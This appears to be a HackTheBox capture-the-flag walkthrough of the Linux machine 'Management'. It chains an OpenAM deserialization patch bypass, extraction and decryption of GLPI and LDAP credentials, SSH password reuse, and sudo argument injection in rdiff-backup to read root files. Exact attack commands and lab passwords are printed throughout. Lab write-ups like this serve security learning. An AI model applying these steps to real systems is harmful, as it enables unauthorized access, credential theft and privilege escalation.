# HackTheBox — Management

**OS:** Linux (Ubuntu)  
**Difficulty:** Hard  
**Date Completed:** December 2026

---

## 📖 Overview

`Management` is a Linux-based Hard machine that begins with an unauthenticated RCE in a Java-based identity and access management tool (OpenAM). The exploit chain bypasses a recent patch by switching the vulnerable JATO deserialization parameter. Initial foothold leads to a GLPI configuration exposure, which yields database credentials. Decrypting the GLPI AES key reveals an LDAP service account password, which is reused for local system access. Finally, an argument injection flaw in a restrictive `sudo` rule for `rdiff-backup` allows for full filesystem read access as `root`.

---

## 🔍 Reconnaissance & Enumeration

An aggressive full-port Nmap scan revealed several open ports, including standard web services and a mix of Java RMI and LDAP endpoints.

~~~~bash
nmap -sC -sV -p- --min-rate 5000 10.129.160.193 -oN full_scan.txt
~~~~

**Key Open Ports:**
- `22/tcp` — OpenSSH (Ubuntu)
- `80/tcp` — HTTP (Nginx, redirects to HTTPS)
- `443/tcp` — HTTPS (Nginx, redirects to `management.htb`)
- `1689/tcp` — Java RMI
- `4444/tcp` — SSL/LDAP
- `50389/tcp` — LDAP (Anonymous bind OK)
- `33381/tcp` — Java RMI

### VHost Discovery
Initial web enumeration indicated virtual hosting. A quick `whatweb` check on `https://management.htb` revealed an Nginx redirect. Using `gobuster` vhost enumeration, no extra subdomains were found on the primary domain. However, inspecting the SSL certificate on port 443 revealed a Subject Alternative Name (SAN) for `sso.management.htb`.

Adding both domains to `/etc/hosts` allowed access to the OpenAM SSO login portal.

---

## 🚪 Foothold (OpenAM RCE)

The SSO portal was identified as **OpenAM 16.1.4**. While this version patches the well-known pre-auth JATO deserialization vulnerability (CVE-2026-33439) via the `jato.pageSession` parameter, the patch failed to sanitize the `jato.clientSession` parameter. 

This allows an unauthenticated attacker to bypass the patch and trigger the exact same unfiltered `ApplicationObjectInputStream` deserialization.

Using a modified public PoC to target `jato.clientSession`, we achieved unauthenticated RCE on the target:

~~~~bash
python3 openam_check.py -url https://sso.management.htb/openam/authservice -c "id"
# Output: uid=996(openam) gid=987(openam) groups=987(openam)
~~~~

*A reverse shell was established via Bash TCP to allow for easier enumeration.*

---

## 🔑 Lateral Movement (GLPI & Credential Decryption)

With a shell as `openam`, the filesystem was enumerated for configuration files. The machine was hosting an instance of **GLPI** (IT Asset Management) at `/opt/glpi`.

### 1. Extracting Database Credentials
Reading the GLPI config file provided the MySQL credentials:

~~~~bash
cat /opt/glpi/config/config_db.php
# Output: public $dbuser = 'glpi'; public $dbpassword = '8rhu0L6Pw4Y7'; public $dbdefault = 'glpidb';
~~~~

### 2. Extracting the LDAP Hash
Using the local MySQL client (the port was firewalled from outside), we queried the `glpi_authldaps` table to find the encrypted password for the LDAP service account:

~~~~bash
mysql -h 127.0.0.1 -u glpi -p'8rhu0L6Pw4Y7' glpidb -N -e 'SELECT rootdn_passwd FROM glpi_authldaps;'
# Output1
~~~~

### 3. Decrypting the LDAP Password
GLPI uses AES encryption with a key stored at `/opt/glpi/config/glpicrypt.key`. Attempting to decrypt the hash manually on our attack machine failed due to the specific IV/padding implementation used by GLPI.

Instead, we leveraged the application's own PHP classes. By defining the `GLPI_CONFIG_DIR` constant and using the `GLPIKey` class via the target's CLI, we successfully decrypted the password:

~~~~php
define("GLPI_CONFIG_DIR", "/opt/glpi/config"); 
require "/opt/glpi/vendor/autoload.php"; 
$key = new GLPIKey(); 
echo $key->decrypt("Output1");
// Output: WpczC40GhTbk
~~~~

### 4. SSH Access
The decrypted LDAP password was reused for the local system user **`owen`**. We successfully authenticated via SSH:

~~~~bash
ssh owen@10.129.160.193
# Password: WpczC40GhTbk
~~~~

*User flag retrieved from `/home/owen/user.txt`.*

---

## 🚀 Privilege Escalation (rdiff-backup Argument Injection)

Running `sudo -l` as `owen` revealed a highly restrictive but vulnerable sudo rule:

~~~~text
(root) NOPASSWD: /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only *
~~~~

The trailing asterisk (`*`) allows arbitrary arguments to be passed to `rdiff-backup`. Furthermore, `rdiff-backup` processes arguments sequentially, meaning the **last** `--restrict-path` flag will override the previous ones.

By utilizing the `--remote-schema` flag, we forced the local client to spawn the `sudo` server process and injected an override for the restricted path, pointing it to `/` (root directory):

~~~~bash
rdiff-backup --remote-schema "sudo /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only --restrict-path %s" backup /::/root /tmp/root_backup
~~~~

This successfully mirrored the `/root` directory to `/tmp/root_backup`, allowing us to read the root flag:

~~~~bash
cat /tmp/root_backup/root.txt
~~~~

*Root flag retrieved.*
*(A root SSH private key was also present in `/tmp/root_backup/.ssh/`, which could be used to establish a persistent root shell).*

---

## 📝 Lessons Learned

1. **Patch Bypass Analysis:** Never assume a patched application is secure. If a patch only sanitizes one specific input parameter (`jato.pageSession`) but misses parallel parameters (`jato.clientSession`) that reach the same vulnerable sink, the vulnerability remains exploitable.
2. **Application-Specific Decryption:** When cryptographic implementations are custom (e.g., GLPI's specific AES IV/padding handling), using the application's own source code (via PHP CLI) is vastly superior to attempting to reverse-engineer the crypto manually.
3. **Sudo Argument Injection:** Restricting paths in `sudo` commands is a dangerous practice, especially with tools that process arguments sequentially or have built-in remote execution features (like `--remote-schema`). Always ensure the exact command is specified without wildcards.
## Root flag retrieved
<img width="526" height="542" alt="image" src="https://github.com/user-attachments/assets/f276aea2-fc24-4ed7-8c77-da0ebde9ffad" />

